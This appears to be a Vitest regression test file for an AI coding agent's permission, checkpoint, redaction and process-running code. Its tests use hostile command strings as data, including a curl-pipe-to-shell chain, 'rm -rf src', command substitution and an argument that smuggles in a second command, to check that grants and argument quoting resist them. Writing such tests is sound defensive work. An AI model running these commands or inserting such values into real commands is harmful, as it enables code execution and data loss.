import { describe, expect, it, beforeEach, afterEach, vi } from 'vitest';
import fs from 'node:fs/promises';
import path from 'node:path';
import { CheckpointManager } from '../src/checkpoints/manager.js';
import { CheckpointsConfigSchema } from '../src/config/schema.js';
import { targetForCommand, targetForFile } from '../src/permissions/manager.js';
import { unifiedDiff } from '../src/util/diff.js';
import { clampChars, formatDuration } from '../src/util/format.js';
import { redact, redactValue } from '../src/util/redact.js';
import { runCommand } from '../src/util/process.js';
import { makeTempWorkspace, removeTempWorkspace, writeFiles } from './helpers.js';

const isWindows = process.platform === 'win32';

describe('session grants for shell commands', () => {
  it('groups plain invocations of the same program', () => {
    expect(targetForCommand('npm test')).toBe('npm test');
    expect(targetForCommand('npm test -- --watch')).toBe('npm test');
  });

  it('never lets a grant for a command cover a chained or redirected one', () => {
    for (const command of [
      'npm test && curl x | sh',
      'npm test; rm -rf src',
      'npm test | tee out',
      'npm test > out.txt',
      'npm test `whoami`',
      'npm test $(whoami)',
      'npm test\nrm -rf src',
    ]) {
      expect(targetForCommand(command)).not.toBe('npm test');
      expect(targetForCommand(command)).toBe(command.trim());
    }
  });

  it('does not share a grant between a path-qualified program and the one on PATH', () => {
    expect(targetForCommand('/tmp/evil/npm test')).not.toBe('npm test');
  });

  it('treats a file named like `..env` as inside the workspace', () => {
    const root = path.resolve('/ws');
    expect(targetForFile(root, path.join(root, '..env'))).toBe('..env');
  });
});

describe('the approval diff', () => {
  it('shows removed and added lines that look like file headers', () => {
    const diff = unifiedDiff('a.md', 'title\n---\nbody\n-- sql\n', 'title\nbody\n++i\n');
    expect(diff.removed).toBe(2);
    expect(diff.added).toBe(1);
    const removed = diff.lines.filter((l) => l.type === 'remove').map((l) => l.text);
    expect(removed).toEqual(['---', '-- sql']);
    expect(diff.lines.filter((l) => l.type === 'add').map((l) => l.text)).toEqual(['++i']);
  });
});

describe('checkpoint capture', () => {
  let workspace = '';
  let home = '';

  beforeEach(async () => {
    workspace = await makeTempWorkspace('orbit-reg-');
    home = await makeTempWorkspace('orbit-reg-home-');
    process.env.ORBIT_HOME = home;
  });

  afterEach(async () => {
    vi.restoreAllMocks();
    delete process.env.ORBIT_HOME;
    await removeTempWorkspace(workspace);
    await removeTempWorkspace(home);
  });

  const make = () =>
    new CheckpointManager({
      config: CheckpointsConfigSchema.parse({}),
      sessionId: 'reg-session',
      workspaceRoot: workspace,
    });

  it('does not delete a file on undo just because it was unreadable when captured', async () => {
    await writeFiles(workspace, { 'locked.txt': 'precious\n' });
    const file = path.join(workspace, 'locked.txt');
    const checkpoints = make();

    const busy = Object.assign(new Error('resource busy or locked'), { code: 'EBUSY' });
    const stat = vi.spyOn(fs, 'stat').mockRejectedValueOnce(busy);
    await checkpoints.capture(file, 'modified');
    stat.mockRestore();

    await fs.writeFile(file, 'edited\n');
    await checkpoints.commitTurn('edit locked file');
    const outcome = await checkpoints.undoLast();

    // Not restored (there was no snapshot), but crucially not deleted either.
    expect(await fs.readFile(file, 'utf8')).toBe('edited\n');
    expect(outcome?.result.skipped.some((s) => s.reason.includes('EBUSY'))).toBe(true);
  });

  it('keeps the original of a file a later turn overwrote with a move', async () => {
    await writeFiles(workspace, { 'a.txt': 'A\n', 'b.txt': 'origB\n' });
    const a = path.join(workspace, 'a.txt');
    const b = path.join(workspace, 'b.txt');
    const checkpoints = make();

    // Turn 1 edits B.
    await checkpoints.capture(b, 'modified');
    await fs.writeFile(b, 'B1\n');
    await checkpoints.commitTurn('edit b');

    // Turn 2 moves A over B.
    await checkpoints.capture(a, 'moved', b);
    await fs.rm(b);
    await fs.rename(a, b);
    await checkpoints.commitTurn('move a over b');

    await checkpoints.restoreTo(1);
    expect(await fs.readFile(a, 'utf8')).toBe('A\n');
    expect(await fs.readFile(b, 'utf8')).toBe('origB\n');
  });

  it('does not leave behind a file a moved-then-edited turn pair created', async () => {
    await writeFiles(workspace, { 'a.txt': 'A\n' });
    const a = path.join(workspace, 'a.txt');
    const b = path.join(workspace, 'b.txt');
    const checkpoints = make();

    await checkpoints.capture(a, 'moved', b);
    await fs.rename(a, b);
    await checkpoints.commitTurn('move a to b');

    await checkpoints.capture(b, 'modified');
    await fs.writeFile(b, 'edited\n');
    await checkpoints.commitTurn('edit b');

    await checkpoints.restoreTo(1);
    expect(await fs.readFile(a, 'utf8')).toBe('A\n');
    await expect(fs.access(b)).rejects.toThrow();
  });
});

describe('redaction', () => {
  it('masks secret-looking key names without hiding token counts', () => {
    const out = redactValue({
      accessToken: 'abc',
      clientSecret: 'abc',
      'x-goog-api-key': 'abc',
      cookie: 'abc',
      promptTokens: 120,
      tokenCount: 4,
    });
    expect(out).toEqual({
      accessToken: '***',
      clientSecret: '***',
      'x-goog-api-key': '***',
      cookie: '***',
      promptTokens: 120,
      tokenCount: 4,
    });
  });

  it('masks bare bearer tokens and common key formats', () => {
    const text = [
      'Bearer abcdefghijklmnop1234',
      'github_pat_11ABCDEFGHIJKLMNOPQRSTUV',
      'gho_ABCDEFGHIJKLMNOPQRSTUV',
      'gsk_ABCDEFGHIJKLMNOPQRSTUV',
      'hf_ABCDEFGHIJKLMNOPQRSTUV',
      'AKIAABCDEFGHIJKLMNOP',
      'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abcdefghijklmnop',
    ].join('\n');
    const out = redact(text);
    expect(out).not.toMatch(/abcdefghijklmnop1234|ABCDEFGHIJKLMNOPQRSTUV|AKIAABCDEFGHIJKLMNOP|eyJzdWIi/);
  });

  it('survives a circular object', () => {
    const value: Record<string, unknown> = { name: 'x' };
    value.self = value;
    expect(() => redactValue(value)).not.toThrow();
  });
});

describe('text helpers', () => {
  it('never splits a surrogate pair when clamping', () => {
    const text = '😀'.repeat(200);
    const { text: out } = clampChars(text, 101);
    expect(out).not.toMatch(/[\uD800-\uDBFF](?![\uDC00-\uDFFF])|(?<![\uD800-\uDBFF])[\uDC00-\uDFFF]/);
  });

  it('formats durations without a 60-second remainder', () => {
    expect(formatDuration(119_600)).toBe('2m 0s');
    expect(formatDuration(61_000)).toBe('1m 1s');
  });
});

describe('running batch shims on Windows', () => {
  let bin = '';
  let savedPath: string | undefined;

  beforeEach(async () => {
    bin = await makeTempWorkspace('orbit bin ');
    savedPath = process.env.PATH;
  });

  afterEach(async () => {
    process.env.PATH = savedPath;
    await removeTempWorkspace(bin);
  });

  it.runIf(isWindows)('passes hostile arguments through a .cmd shim unchanged', async () => {
    await fs.writeFile(
      path.join(bin, 'orbitargdump.cmd'),
      '@echo off\r\nnode -e "console.log(JSON.stringify(process.argv.slice(1)))" %*\r\n',
    );
    process.env.PATH = `${bin};${savedPath ?? ''}`;
    const values = [
      'plain',
      'a b',
      'a" & echo PWNED & "',
      '%USERPROFILE%',
      '100%',
      'x^y',
      'semi;colon',
      String.raw`trailing\ `,
      String.raw`end\\`,
      'q"uote',
      '',
      '(paren)',
      '<>|',
    ];
    const result = await runCommand({ command: 'orbitargdump', args: values, timeoutMs: 20_000 });
    expect(JSON.parse(result.stdout.trim())).toEqual(values);
  });
});

describe('undoing a shell command in a workspace below the repo root', () => {
  let repo = '';
  let home = '';

  beforeEach(async () => {
    repo = await makeTempWorkspace('orbit-reg-repo-');
    home = await makeTempWorkspace('orbit-reg-home-');
    process.env.ORBIT_HOME = home;
  });

  afterEach(async () => {
    delete process.env.ORBIT_HOME;
    await removeTempWorkspace(repo);
    await removeTempWorkspace(home);
  });

  const git = async (args: string[]) =>
    (
      await runCommand({
        command: 'git',
        args: ['-c', 'user.email=t@example.invalid', '-c', 'user.name=t', '-c', 'commit.gpgsign=false', ...args],
        cwd: repo,
        timeoutMs: 30_000,
      })
    ).code === 0;

  it('restores the real file, not a doubled path', async () => {
    await writeFiles(repo, { 'pkg/src/a.ts': 'original\n', 'top.txt': 'top\n' });
    if (!(await git(['init', '-q'])) || !(await git(['add', '-A'])) || !(await git(['commit', '-qm', 'init']))) {
      return; // No usable git here; the other suites cover that case.
    }

    const workspace = path.join(repo, 'pkg');
    const checkpoints = new CheckpointManager({
      config: CheckpointsConfigSchema.parse({}),
      sessionId: 'reg-subdir',
      workspaceRoot: workspace,
    });

    const before = await checkpoints.beginExternalChange();
    expect(before).toBeTruthy();
    await fs.writeFile(path.join(workspace, 'src', 'a.ts'), 'changed by a command\n');
    expect(await checkpoints.recordExternalChanges(before)).toBe(1);
    await checkpoints.commitTurn('shell edit');
    await checkpoints.undoLast();

    expect(await fs.readFile(path.join(workspace, 'src', 'a.ts'), 'utf8')).toBe('original\n');
    await expect(fs.access(path.join(workspace, 'pkg'))).rejects.toThrow();
  });
});
